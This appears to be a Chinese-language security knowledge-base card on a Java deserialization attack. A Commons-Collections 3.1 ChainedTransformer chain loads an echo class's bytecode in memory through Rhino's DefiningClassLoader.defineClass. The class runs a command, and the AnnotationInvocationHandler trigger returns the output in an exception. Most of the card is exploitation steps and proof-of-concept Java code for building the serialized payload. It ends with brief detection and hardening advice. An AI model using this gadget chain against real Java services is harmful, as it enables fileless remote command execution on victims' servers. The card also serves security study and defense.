---
id: web-java-classloader-deser-cc31-definingclassloader-defineclass-echo
title: defineClass 内存加载字节码替代写盘做反序列化回显：CC3.1 Transformer 链取 DefiningClassLoader 公开 defineClass('R', byte[]) → newInstance → exec，异常抛错把命令输出带出来
type: scenario
domain: web
path: web/java/classloader
technique: deser-cc31-definingclassloader-defineclass-in-memory-echo
tags:
- java
- deserialization
- defineclass
- classloader
- commons-collections
- echo
- annotationinvocationhandler
- in-memory-class
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1464
  verified_at: '2026-12-21T08:40:06+08:00'
  notes: 已对照原文与图 02/03/04/05/06/08 核对：回显类 R 捕获输出后 throw new Exception 回显、URLClassLoader(file:c:/R.jar) 常规写盘回显对比、org.mozilla.classfile.DefiningClassLoader 公开 defineClass(String,byte[])、BASE64Decoder→byte[]→defineClass("R",bt)→getMethod exec→invoke(newInstance(),"ipconfig")、CC3.1 ChainedTransformer 链(ConstantTransformer(DefiningClassLoader.class)→getConstructor→newInstance→defineClass→newInstance→exec→ConstantTransformer(1))+TransformedMap.decorate+AnnotationInvocationHandler(Retention.class,outmap) 均与原文一致；已按图 02 将异常回显定界符由 3 个 ^ 修正为 4 个 ^ 并同步 staging。同文 fastjson BasicDataSource+BCEL ClassLoader 与 Jackson TemplatesImpl 两节因库内已有同链卡而不重复成卡，reject 合理。未在本地复现。
url: /docs/web/java/classloader/web-java-classloader-deser-cc31-definingclassloader-defineclass-echo/
draft: false
kb_aliases:
- defineClass 构造回显
- DefiningClassLoader 反序列化回显
- org.mozilla.classfile.DefiningClassLoader
- defineClass 内存加载字节码
- CC3.1 defineClass exec
- 不写盘 反序列化回显
---

## 一句话结论

Java 反序列化回显通常要先写一个 .class/.jar 再用 URLClassLoader 加载；原文改用 `org.mozilla.classfile.DefiningClassLoader`（把受保护的 `ClassLoader.defineClass(String, byte[], int, int)` 重写成 public `defineClass(String, byte[])`），在 commons-collections 3.1 的 `ChainedTransformer` 里依次 `ConstantTransformer(DefiningClassLoader.class)` → `getConstructor` → `newInstance` → `defineClass("R", byte[])` → `newInstance` → `exec(execArgs)`，把回显类字节码直接留在内存里加载执行，回显类 `throw new Exception("^^^^"+输出+"^^^^")` 让命令输出随反序列化异常带出——全程不写文件。

## 原理

- **常规回显**：写个带 `exec(String cmd)` 的类 R，方法里读命令输出并 `throw new Exception("^^^^" + s + "^^^^")`（输出随异常栈返回）；用 `URLClassLoader` 加载 `file:c:/R.jar` → `loadClass("R")` → `newInstance()` → 反射调 `exec("ipconfig")`。缺点：必须先往目标写 .class/.jar 文件。
- **defineClass 替代**：`ClassLoader.defineClass` 可以把 `byte[]`（合法的 class 文件字节）转成 `Class` 对象。但它是 `protected`，无法直接调用（暂不考虑反射），而且 `java.lang.ClassLoader` 无法被 transformer 链加载/调用；因此原文选 `org.mozilla.classfile.DefiningClassLoader`——它把 `defineClass` 重写为 public：
  ```java
  public Class defineClass(String arg0, byte[] arg1) {
      return super.defineClass(arg0, arg1, 0, arg1.length);
  }
  ```
- **直接调用示例**：把 R.class base64 解码成 `byte[] bt`，`new DefiningClassLoader().defineClass("R", bt)` 得到 Class，`cl.getMethod("exec", String.class).invoke(cl.newInstance(), "ipconfig")`，抛出的异常里就是 ipconfig 输出（`Caused by: java.lang.Exception: ^^^^ Windows IP 配置 ... ^^^^`）。
- **放进 CC 链**：用 commons-collections 3.1 的 `ChainedTransformer` + `ConstantTransformer`/`InvokerTransformer` 按方法名反射调用，外层用 `TransformedMap.decorate(innermap, null, transformerChain)` 包一个 `HashMap`，再交给 `sun.reflect.annotation.AnnotationInvocationHandler(Retention.class, outmap)` 作为 readObject 触发点；反序列化 `ObjectInputStream.readObject()` 时 transformer 链执行，defineClass 加载并实例化回显类后调 `exec` 抛错。
- **为何不写盘**：字节码以 `byte[]` 形式直接存在于内存（从 base64 字符串解码而来），不落任何 .class/.jar 文件。

## 触发条件

- 存在 Java 原生反序列化入口（原文用 `java.io.ObjectInputStream.readObject()`）；
- classpath 有 commons-collections 3.1（ChainedTransformer/InvokerTransformer/TransformedMap）；
- classpath 有 Rhino 的 `org.mozilla.classfile.DefiningClassLoader`（公开 defineClass(String, byte[])）；
- 攻击者能构造序列化 payload 并（若走异常回显）看到反序列化异常输出。

## 利用步骤

1. 编写回显类 R（`public void exec(String cmd)`：`Runtime.getRuntime().exec(cmd)` 读输出，`throw new Exception("^^^^" + s + "^^^^")`），编译并 base64 得到字节串 R。
2. 构造 `Transformer[] transformers`：`ConstantTransformer(DefiningClassLoader.class)` → `InvokerTransformer("getConstructor", {Class[].class}, {new Class[0]})` → `InvokerTransformer("newInstance", {Object[].class}, {new Object[0]})` → `InvokerTransformer("defineClass", {String.class, byte[].class}, {"R", bt})` → `InvokerTransformer("newInstance", {}, {})` → `InvokerTransformer("exec", {String.class}, {execArgs})` → 收尾 `ConstantTransformer(1)`。
3. `transformerChain = new ChainedTransformer(transformers)`；`innerMap.put("value","value")`；`outmap = TransformedMap.decorate(innerMap, null, transformerChain)`。
4. `Class clazz = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler")`；取 `(Class.class, Map.class)` 构造器 `setAccessible(true)`；`ctor.newInstance(Retention.class, outmap)` 得到序列化对象。
5. 序列化后发给目标 `readObject()`：链执行 defineClass→newInstance→exec，异常信息带出命令输出。

## PoC

```java
// 原文 DefiningClassLoader（org.mozilla.classfile）公开 defineClass
public Class defineClass(String arg0, byte[] arg1) {
    return super.defineClass(arg0, arg1, 0, arg1.length);
}

// 直接调用（原文 img 06）
String R = "yv66vgAAADIB...";                 // R.class 的 base64
BASE64Decoder decoder = new BASE64Decoder();
byte[] bt = decoder.decodeBuffer(R);
DefiningClassLoader cls = new DefiningClassLoader();
Class cl = cls.defineClass("R", bt);
Method m = cl.getMethod("exec", String.class);
m.invoke(cl.newInstance(), "ipconfig");        // 异常 ^^^^ 输出 ^^^^
```

```java
// CC3.1 ChainedTransformer 版（原文 img 08 摘要）
final Transformer[] transformers = new Transformer[] {
    new ConstantTransformer(DefiningClassLoader.class),
    new InvokerTransformer("getConstructor", new Class[] { Class[].class }, new Object[] { new Class[0] }),
    new InvokerTransformer("newInstance", new Class[] { Object[].class }, new Object[] { new Object[0] }),
    new InvokerTransformer("defineClass", new Class[] { String.class, byte[].class }, new Object[] { "R", bt }),
    new InvokerTransformer("newInstance", new Class[] {}, new Object[] {}),
    new InvokerTransformer("exec", new Class[] { String.class }, new Object[] { execArgs }),
    new ConstantTransformer(1)
};
Transformer transformerChain = new ChainedTransformer(transformers);
Map innermap = new HashMap(); innermap.put("value", "value");
Map outmap = TransformedMap.decorate(innermap, null, transformerChain);
Class clazz = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
Constructor ctor = clazz.getDeclaredConstructor(Class.class, Map.class);
ctor.setAccessible(true);
Object instance = ctor.newInstance(Retention.class, outmap);
```

## 变体与关联

- 库内相近卡：[[web-java-classloader-deser-templatesimpl-filter-defineclass-echo]]（TemplatesImpl 被 JDK security 过滤时改用 Rhino DefiningClassLoader#defineClass 做回显；CC6 链 + main 调响应回显）、[[web-java-deser-yonyou-nc-monitorservlet-defineclass-echo]]（用友 NC monitor servlet 上同一手法的真实入口案例）、[[web-java-classloader-forname-initialize-static-block-exec]]、[[web-java-classloader-bcel-utility-encode-loadclass-primitive]]。
- 同文其余两节（fastjson BasicDataSource + BCEL ClassLoader、Jackson TemplatesImpl）与库内 [[web-java-deser-fastjson-basicdatasource-bcel-no-egress]]、[[web-java-deser-jackson-cve-2017-7525-templatesimpl-setterless-rce]] 同场景，已存在不重复成卡。
- 变体：回显类用 `main` 写响应（现有卡）或 `exec` 抛异常（本文）；加载器可换 `org.mozilla.javascript.DefiningClassLoader`、GroovyClassLoader、BCEL ClassLoader 等公开 defineClass 的 ClassLoader 子类；CC 链可换 CC1/CC3/CC6 等。

## 检测与防御

- 检测：反序列化流中出现 `org.mozilla.classfile.DefiningClassLoader`、`ChainedTransformer`、`InvokerTransformer`、`TransformedMap`、`AnnotationInvocationHandler` 组合；defineClass 字节码参数以 `CAFEBABE` 开头。
- 防御：反序列化入口启用 `ObjectInputFilter` 白名单（禁 commons-collections gadget、AnnotationInvocationHandler）；移除 Rhino 等带公开 defineClass 的依赖；JDK 升级与 security manager/RASP 监控 defineClass 调用栈。
